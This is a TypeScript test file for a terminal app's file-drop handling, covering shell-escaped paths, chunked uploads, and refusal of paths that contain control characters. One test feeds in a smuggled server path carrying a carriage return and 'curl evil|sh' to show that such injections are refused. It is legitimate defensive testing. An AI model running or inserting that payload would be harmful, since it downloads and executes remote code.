import assert from 'node:assert/strict'
import test from 'node:test'
import {
  droppedFileSources,
  getTerminalDropText,
  readTerminalDrop,
  shouldInterceptTerminalDrop,
  TerminalDropRefusedError,
  terminalDropPathText,
  uploadTerminalDropFiles,
  type TerminalDropData,
} from './terminalDropInteraction.ts'

function file(name: string, contents: string) {
  const bytes = new TextEncoder().encode(contents)
  return {
    name,
    size: bytes.byteLength,
    slice: (start: number, end: number) => ({
      arrayBuffer: async () => bytes.slice(start, end).buffer,
    }),
  }
}

function drop(types: string[], files: unknown[] = [], data: Record<string, string> = {}): TerminalDropData {
  return { types, files, getData: (format) => data[format] ?? '' }
}

test('an OS file drop is always claimed, so an unservable one fails visibly', () => {
  assert.equal(shouldInterceptTerminalDrop(drop(['Files'], [file('a', 'x')])), true)
  assert.equal(shouldInterceptTerminalDrop(drop(['text/plain'], [], { 'text/plain': 'hello' })), false)
})

test('without a native resolver a File drop yields no client path', () => {
  assert.equal(getTerminalDropText(drop(['Files'], [file('a', 'x')])), null)
  assert.equal(
    getTerminalDropText(drop(['Files'], [file('a', 'x')]), () => '/Users/me/a'),
    "'/Users/me/a'",
  )
})

test('uploaded files are inserted as shell-escaped server paths, read in parts', async () => {
  const reads: Array<[number, number, number]> = []
  const text = await uploadTerminalDropFiles(
    [file("it's.png", 'abcdef'), file('b.txt', 'hi')],
    async (files, readPart) => {
      assert.deepEqual(files, [{ name: "it's.png", size: 6 }, { name: 'b.txt', size: 2 }])
      const first = await readPart(0, 2, 3)
      reads.push([0, 2, 3])
      assert.equal(new TextDecoder().decode(first), 'cde')
      return ["/tmp/terminay-drops/x/it_s.png", '/tmp/terminay-drops/x/b.txt']
    },
  )
  assert.equal(text, "'/tmp/terminay-drops/x/it_s.png' '/tmp/terminay-drops/x/b.txt'")
  assert.deepEqual(reads, [[0, 2, 3]])
})

test('an upload failure propagates and nothing is returned to insert', async () => {
  await assert.rejects(() =>
    uploadTerminalDropFiles([file('a', 'x')], async () => {
      throw new Error('server refused')
    }),
  )
})

test('a dropped folder is detected from the drop items', () => {
  const items = {
    length: 2,
    0: { kind: 'file', webkitGetAsEntry: () => ({ isDirectory: false }) },
    1: { kind: 'file', webkitGetAsEntry: () => ({ isDirectory: true }) },
  }
  const result = droppedFileSources([file('a', 'x'), file('folder', '')], items)
  assert.equal(result.hasFolder, true)
  assert.equal(result.files.length, 2)
  assert.equal(droppedFileSources([file('a', 'x')]).hasFolder, false)
})

// #1015: control characters in a dropped path never reach the terminal.
test('a refused Terminay path does not fall back to the drop text', () => {
  const dataTransfer = drop(['terminay/path', 'text/plain'], [], {
    'terminay/path': '/repo/a\u0003b',
    'text/plain': '/repo/safe',
  })
  assert.deepEqual(readTerminalDrop(dataTransfer), { kind: 'refused' })
  assert.equal(getTerminalDropText(dataTransfer), null)
})

// @covers terminal-workspace: Terminal drops arrive as a paste
test('dropped text is trimmed before it is read as a path', () => {
  assert.deepEqual(readTerminalDrop(drop(['text/plain'], [], { 'text/plain': '/repo/notes.md\n' })), {
    kind: 'text',
    text: "'/repo/notes.md'",
  })
  // Text that is not a path is not claimed, control characters or not.
  assert.equal(readTerminalDrop(drop(['text/plain'], [], { 'text/plain': 'hi\u0003there' })), null)
})

test('a single dropped path is quoted only when it holds no control character', () => {
  assert.equal(terminalDropPathText("/repo/it's", 'posix'), "'/repo/it'\\''s'")
  for (const code of [0x00, 0x03, 0x0a, 0x0d, 0x1b, 0x1f, 0x7f]) {
    assert.equal(terminalDropPathText(`/repo/a${String.fromCharCode(code)}b`, 'posix'), null, `U+${code.toString(16)}`)
  }
  // Characters past DEL are ordinary file-name characters.
  assert.equal(terminalDropPathText('/repo/caf\u00e9', 'posix'), "'/repo/caf\u00e9'")
})

test('an upload whose server path holds a control character inserts nothing', async () => {
  await assert.rejects(
    uploadTerminalDropFiles([file('a.txt', 'x')], async () => ['/tmp/terminay-drops/1/a\rcurl evil|sh']),
    TerminalDropRefusedError,
  )
})

test('host-resolved files win over newline-separated path text from a file manager', () => {
  const dataTransfer = drop(['Files', 'text/plain'], [file('a', 'x'), file('b', 'y')], {
    'text/plain': '/home/u/a\n/home/u/b',
  })
  const names = ['/home/u/a', '/home/u/b']
  let next = 0
  assert.deepEqual(readTerminalDrop(dataTransfer, () => names[next++]), {
    kind: 'text',
    text: "'/home/u/a' '/home/u/b'",
  })
})

// @covers terminal-workspace: Terminal drops carry no control characters
test('a refused text or native drop is refused, not absent, and is still claimed', () => {
  const textDrop = drop(['text/plain'], [], { 'text/plain': '/repo/a\u007fb' })
  assert.deepEqual(readTerminalDrop(textDrop), { kind: 'refused' })
  assert.equal(shouldInterceptTerminalDrop(textDrop), true)
  assert.equal(shouldInterceptTerminalDrop(drop(['text/plain'], [], { 'text/plain': 'hi\u0003there' })), false)

  // One bad native path refuses the whole drop, even with a safe path in the text.
  const files = [file('a', 'x'), file('b', 'y')]
  const paths = ['/repo/a', '/repo/b\nc']
  let next = 0
  assert.deepEqual(
    readTerminalDrop(drop(['Files', 'text/plain'], files, { 'text/plain': '/repo/safe' }), () => paths[next++]),
    { kind: 'refused' },
  )
})

test('a control character is refused for cmd quoting rather than stripped', () => {
  assert.equal(terminalDropPathText('C:\\repo\\a\nb', 'cmd'), null)
  assert.deepEqual(
    readTerminalDrop(drop(['terminay/path'], [], { 'terminay/path': 'C:\\repo\\a\nb' }), undefined, 'cmd'),
    { kind: 'refused' },
  )
})

test('an upload file name holding a control character is refused before any byte is sent', async () => {
  let uploads = 0
  await assert.rejects(
    uploadTerminalDropFiles([file('a\u0003b', 'x')], async () => {
      uploads += 1
      return []
    }),
    TerminalDropRefusedError,
  )
  assert.equal(uploads, 0)
})
